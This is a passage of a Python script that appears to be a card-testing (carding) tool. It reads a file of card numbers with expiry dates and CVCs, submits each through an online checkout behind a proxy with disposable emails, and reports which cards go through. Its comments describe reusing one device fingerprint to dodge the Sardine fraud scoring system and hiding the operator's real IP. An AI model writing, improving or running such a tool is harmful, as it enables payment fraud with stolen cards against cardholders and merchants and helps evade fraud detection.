        # report it as pending rather than as a timeout ("did it go through?").
        pay_status = str((data.get('payment') or {}).get('status') or '').lower()
        if data.get('status') == 'completed' and pay_status == 'processing':
            # The session completed but the processor never answered. With the
            # element tokenization a real attempt resolves in ~3s (succeeded or
            # declined); a payment that is still `processing` after the grace
            # window never reached the card network — the page shows
            # "Incomplete" and no money moved. Reporting it as a charge would
            # be a false positive, so it stays pending with the reason.
            pay_id = str((data.get('payment') or {}).get('id') or '')
            settle_s = (f'{int(time.monotonic() - settle_since)}s'
                        if settle_since is not None else '?')
            return 'pending', (
                f'payment processing'
                f'{f" ({pay_id})" if pay_id else ""} · no processor answer in '
                f'{settle_s} — not charged (incomplete)')[:300]
        return 'timeout', f'timed out after {int(waited)}s — processor did not resolve (last: {confirm_detail})'[:300]

    final_kind = confirm_kind if confirm_kind != 'unknown' else submit_kind
    final_detail = confirm_detail if confirm_kind != 'unknown' else submit_detail
    return final_kind, final_detail


def main():
    banner()

    # ─────────────────────────────  Input  ──────────────────────────────
    section('Input')
    checkout_input = ask('Checkout URL')
    card_file = ask('Card file', hint='cards.txt · CC|MM|YY|CVC per line')
    proxy_input = ask('Proxy', hint='(blank = none)')

    try:
        checkout_id = parse_checkout(checkout_input)
        cards = read_cards(card_file)
    except ValueError as exc:
        line_err(exc)
        return

    # ───────────────────────────  Preflight  ────────────────────────────
    section('Preflight')
    line_ok('Cards', f'{len(cards)} loaded from {card_file}')

    proxies = None
    egress_country = None
    if proxy_input:
        try:
            proxies = parse_proxy(proxy_input)
        except ValueError as exc:
            line_err(f'proxy: {exc}')
            return
        with working('Testing proxy…'):
            egress_ip, egress_country, perr = check_proxy(proxies)
        if egress_ip:
            line_ok('Proxy', f'{mask_proxy(proxies)}   egress {egress_ip} ({egress_country or "?"})')
        else:
            line_err(f'proxy unreachable — {perr or "no response"}')
            if not Confirm.ask('  [warn]Continue with your REAL IP exposed?[/]',
                               default=False, console=console):
                return
            proxies = None

    summary = Table.grid(padding=(0, 3))
    summary.add_column(justify='right', style='label', no_wrap=True)
    summary.add_column(style='value')
    summary.add_row('Entry', escape(checkout_id))
    summary.add_row('Cards', str(len(cards)))
    summary.add_row('Proxy', (f'{mask_proxy(proxies)}  → {egress_country or "?"}'
                               if proxies else '[warn]none — real IP[/]'))
    console.print()
    console.print(Panel(summary, title='[accent]Preflight summary[/]', title_align='left',
                        border_style='accent2', padding=(1, 2), width=PANEL_W))

    # ──────────────────────────────  Run  ───────────────────────────────
    section('Run')
    console.print('  [muted]CC|MM|YY|CVC  ·  email  ·  Response[/]')

    global QUIET
    QUIET = True
    try:
        from Email import EmailNator
        email_client = EmailNator()

        # Reuse one device fingerprint across the whole batch — a fresh
        # identity per card looks like a fleet of one-shot devices to
        # Sardine, which scores a device-first-seen-seconds-ago as high
        # risk (DeviceAgeHours signal in WHOP.md §4B).
        batch_identity = generate_identity()

        for raw, card in cards:
            email = None
            for _ in range(3):
                email = email_client.generate_email()
                if email:
                    break
            if not email:
                console.print(f'  [warn]?[/] [value]{raw:<27}[/] [warn]no email generated — skipped[/]')
                continue
            try:
                kind, detail = run_checkout(checkout_id, card, email, proxies,
                                            identity=batch_identity)
            except requests.RequestException as exc:
                kind, detail = 'unknown', f'network error: {exc}'
            style, _ = OUTCOME_STYLE.get(kind, OUTCOME_STYLE['unknown'])
            console.print(f'  [{style}]{raw:<27}[/] [muted]·[/] [value]{email:<28}[/] [muted]·[/] [{style}]{escape(detail)}[/]')
    finally:
        QUIET = False

    console.print()


if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt:
        console.print('\n[muted]aborted[/]\n')
    except requests.RequestException as exc:
        console.print(f'\n  [err]✗ network error:[/] {escape(str(exc))}\n')
